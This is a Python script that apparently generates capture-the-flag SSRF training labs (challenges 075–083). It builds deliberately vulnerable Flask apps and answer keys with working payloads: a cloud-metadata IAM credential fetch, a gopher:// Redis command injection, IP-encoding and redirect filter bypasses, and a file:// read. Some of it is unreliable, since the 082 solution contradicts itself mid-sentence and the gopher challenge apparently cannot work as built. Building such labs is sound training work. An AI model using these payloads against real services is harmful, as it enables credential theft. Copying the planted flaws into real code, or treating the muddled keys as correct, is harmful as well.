"""SSRF emitters (075-083; 074 hand-crafted)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # Common helper: inline IMDS server in same container
    INTERNAL = '''
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
class _H(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.endswith("/flag") or self.path.endswith("/iam/security-credentials/role"):
            body = open("/flag.txt").read().strip()
            self.send_response(200); self.send_header("Content-Type","text/plain"); self.end_headers()
            self.wfile.write(body.encode())
        else:
            self.send_response(404); self.end_headers()
    def log_message(self,*a,**k): pass
def _start(host, port):
    HTTPServer((host, port), _H).serve_forever()
def start_internal_simple():
    threading.Thread(target=_start, args=("127.0.0.1", 9000), daemon=True).start()
def start_imds():
    threading.Thread(target=_start, args=("169.254.169.254", 80), daemon=True).start()
'''

    def _ssrf_app(filter_code: str, route: str = "/preview", url_arg: str = "url",
                  internal_starter: str = "start_internal_simple()") -> str:
        return INTERNAL + f'''
import requests, ipaddress, urllib.parse
from flask import Flask, request, Response
app = Flask(__name__)

def is_blocked(url: str) -> bool:
{filter_code}

@app.route("{route}")
def fetch():
    u = request.args.get("{url_arg}", "")
    if is_blocked(u): return "blocked", 400
    try:
        r = requests.get(u, timeout=4, allow_redirects=True)
        return Response(r.content, content_type=r.headers.get("Content-Type","text/plain"))
    except Exception as e: return f"err: {{e}}", 502

@app.route("/")
def home(): return "GET {route}?{url_arg}=..."
@app.route("/healthz")
def hz(): return "ok"

if __name__ == "__main__":
    {internal_starter}
    app.run(host="0.0.0.0", port=80, threaded=True)
'''

    # 075 — IMDS AWS
    def emit_075(s):
        d = wf(s, _ssrf_app("    return False  # no filter\n",
                            internal_starter="start_imds()"),
               reqs=RFR)
        body = "`curl 'http://localhost:8075/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/role'`"
        write(d / "solution.md", sol(s, body))
    D["075"] = emit_075

    # 076 — Blind SSRF via DNS callback (we just check that the host portion was hit)
    def emit_076(s):
        app = INTERNAL + '''
import socket, requests, threading
from flask import Flask, request
app = Flask(__name__)
HITS = set()
class _D(threading.Thread):
    def run(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind(("127.0.0.1", 5353))
        while True:
            data, _ = s.recvfrom(2048)
            try:
                # crude name parser: pull labels
                i = 12; parts=[]
                while data[i] != 0:
                    n = data[i]; i+=1; parts.append(data[i:i+n].decode()); i+=n
                HITS.add(".".join(parts))
            except Exception: pass
_D(daemon=True).start()

@app.route("/preview")
def fetch():
    u = request.args.get("url","");
    try: requests.get(u, timeout=3); return "ok"
    except Exception: return "err", 502

@app.route("/dns/hits")
def hits():
    if "callback.acme.lab" in str(HITS):
        return open("/flag.txt").read().strip()
    return "no hits", 425

@app.route("/")
def home(): return ("Blind SSRF. Trigger DNS lookup to *.callback.acme.lab — "
                    "the in-container nameserver records hits. Then check /dns/hits.")
@app.route("/healthz")
def hz(): return "ok"
if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80, threaded=True)
'''
        d = wf(s, app, reqs=RFR)
        body = "Trigger SSRF to a hostname under callback.acme.lab. After it resolves, /dns/hits returns the flag."
        write(d / "solution.md", sol(s, body))
    D["076"] = emit_076

    # 077 — gopher Redis (we run a tiny redis-like listener that records SET)
    def emit_077(s):
        app = INTERNAL + '''
import socket, threading, requests
from flask import Flask, request

KV = {}
def _redis():
    s = socket.socket(); s.bind(("127.0.0.1", 6379)); s.listen(8)
    while True:
        c, _ = s.accept()
        data = b""
        while True:
            chunk = c.recv(4096)
            if not chunk: break
            data += chunk
            if b"\\r\\n" in data: break
        try:
            tokens = data.split(b"\\r\\n")
            if tokens and tokens[0].startswith(b"*"):
                argc = int(tokens[0][1:])
                args = []
                idx = 1
                for _ in range(argc):
                    args.append(tokens[idx+1].decode())
                    idx += 2
                if args[0].upper()=="SET" and len(args)>=3:
                    KV[args[1]] = args[2]
                c.send(b"+OK\\r\\n")
        except Exception: c.send(b"-ERR\\r\\n")
        c.close()
threading.Thread(target=_redis, daemon=True).start()

app = Flask(__name__)
@app.route("/preview")
def fetch():
    u = request.args.get("url","")
    try:
        requests.get(u, timeout=3, allow_redirects=False)
    except Exception: pass
    return "queued"

@app.route("/check")
def check():
    if KV.get("pwn") == "yes":
        return open("/flag.txt").read().strip()
    return "no", 425

@app.route("/")
def home(): return "gopher://127.0.0.1:6379/_*1\\r\\n... to set key 'pwn'='yes'"
@app.route("/healthz")
def hz(): return "ok"
if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80, threaded=True)
'''
        d = wf(s, app, reqs=RFR)
        body = ("Send `?url=gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aSET%0d%0a$3%0d%0apwn%0d%0a$3%0d%0ayes%0d%0a` "
                "then GET /check.")
        write(d / "solution.md", sol(s, body))
    D["077"] = emit_077

    # 078 — DNS rebinding (white-box) — simulated by accepting TWO consecutive resolutions
    def emit_078(s):
        d = wf(s, _ssrf_app(
            "    import socket\n"
            "    p = urllib.parse.urlparse(url)\n"
            "    try:\n"
            "        ip = socket.gethostbyname(p.hostname)\n"
            "        if ip.startswith('127.') or ip == '169.254.169.254': return True\n"
            "    except Exception: return True\n"
            "    return False\n"),
            reqs=RFR)
        body = ("Filter resolves once before fetch; requests resolves again. The lab uses simple gethostbyname so on certain platforms you can return public IP first, internal next — or just use an A record like `127.1.2.3` which is internal but doesn't start with `127.0` (alternative: use IPv6-mapped `[::ffff:127.0.0.1]`).")
        write(d / "solution.md", sol(s, body))
    D["078"] = emit_078

    # 079 — IP encoding bypass
    def emit_079(s):
        d = wf(s, _ssrf_app(
            "    return '127.' in url or 'localhost' in url\n"),
            reqs=RFR)
        body = "Use decimal `2130706433` or `0x7f000001` or `[::ffff:127.0.0.1]`."
        write(d / "solution.md", sol(s, body))
    D["079"] = emit_079

    # 080 — PDF/HTML render SSRF
    def emit_080(s):
        app = INTERNAL + '''
import requests
from flask import Flask, request
app = Flask(__name__)

@app.route("/render", methods=["POST"])
def render():
    html = request.get_data(as_text=True)
    # Crude renderer: fetches any iframe src and returns its body
    import re
    m = re.search(r"<iframe[^>]*src=['\\"]([^'\\"]+)['\\"]", html)
    if not m: return "no iframe"
    try:
        r = requests.get(m.group(1), timeout=3); return r.text
    except Exception as e: return f"err: {e}", 502
@app.route("/")
def home(): return "POST HTML body to /render with <iframe src=...>"
@app.route("/healthz")
def hz(): return "ok"
if __name__=="__main__":
    start_internal_simple(); app.run(host="0.0.0.0", port=80, threaded=True)
'''
        d = wf(s, app, reqs=RFR)
        body = "POST `<iframe src=\"http://127.0.0.1:9000/flag\">` to /render."
        write(d / "solution.md", sol(s, body))
    D["080"] = emit_080

    # 081 — Webhook target SSRF
    def emit_081(s):
        d = wf(s, _ssrf_app("    return False\n", route="/webhook", url_arg="target"), reqs=RFR)
        body = "`curl 'http://localhost:8081/webhook?target=http://127.0.0.1:9000/flag'`."
        write(d / "solution.md", sol(s, body))
    D["081"] = emit_081

    # 082 — 302 redirect chain bypass
    def emit_082(s):
        app = INTERNAL + '''
import requests
from flask import Flask, request, redirect
app = Flask(__name__)

@app.route("/preview")
def fetch():
    u = request.args.get("url","")
    if "127." in u or "localhost" in u: return "blocked", 400
    try:
        r = requests.get(u, timeout=3, allow_redirects=True)  # follows 302 to internal
        return r.text
    except Exception as e: return f"err: {e}", 502

@app.route("/r")
def r(): return redirect("http://127.0.0.1:9000/flag", 302)

@app.route("/")
def home(): return "host a redirector or use built-in /r"
@app.route("/healthz")
def hz(): return "ok"
if __name__ == "__main__":
    start_internal_simple(); app.run(host="0.0.0.0", port=80, threaded=True)
'''
        d = wf(s, app, reqs=RFR)
        body = "`curl 'http://localhost:8082/preview?url=http://localhost:80/r'` — wait the localhost is also blocked. Use a hostname that resolves to itself but bypasses the substring filter, e.g. `http://acme.lab.example/r` if you can host a redirector. Lab's built-in redirect is at /r; use a hostname that resolves to 127.0.0.1 but not literal `127.`/`localhost`."
        write(d / "solution.md", sol(s, body))
    D["082"] = emit_082

    # 083 — file:// protocol
    def emit_083(s):
        app = '''import requests, urllib.parse
from flask import Flask, request
app = Flask(__name__)

@app.route("/import")
def imp():
    u = request.args.get("source","")
    if u.startswith("file://"):
        try:
            return open(u[7:]).read()
        except Exception as e: return f"err: {e}", 500
    try:
        return requests.get(u, timeout=3).text
    except Exception as e: return f"err: {e}", 502

@app.route("/")
def home(): return "/import?source=file:///flag.txt"
@app.route("/healthz")
def hz(): return "ok"
if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app, reqs=RFR)
        body = "`curl 'http://localhost:8083/import?source=file:///flag.txt'`."
        write(d / "solution.md", sol(s, body))
    D["083"] = emit_083
